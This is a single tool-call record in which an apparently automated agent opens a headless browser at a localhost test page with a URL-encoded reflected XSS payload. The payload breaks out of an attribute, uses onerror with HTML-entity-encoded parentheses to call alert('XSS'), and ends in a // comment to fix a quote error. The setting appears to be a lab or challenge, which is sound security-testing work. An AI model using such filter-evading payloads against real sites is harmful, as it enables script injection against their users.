# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, navigate to payload with // comment to fix trailing quote syntax error and check if alert fires","directly_call_identifier":"browser_navigate_fixed_entity_payload","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"xss-verify","timeout":15,"url":"http://127.0.0.1:32833/page?name=x%22%20onerror%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%2F%2F"}}
```

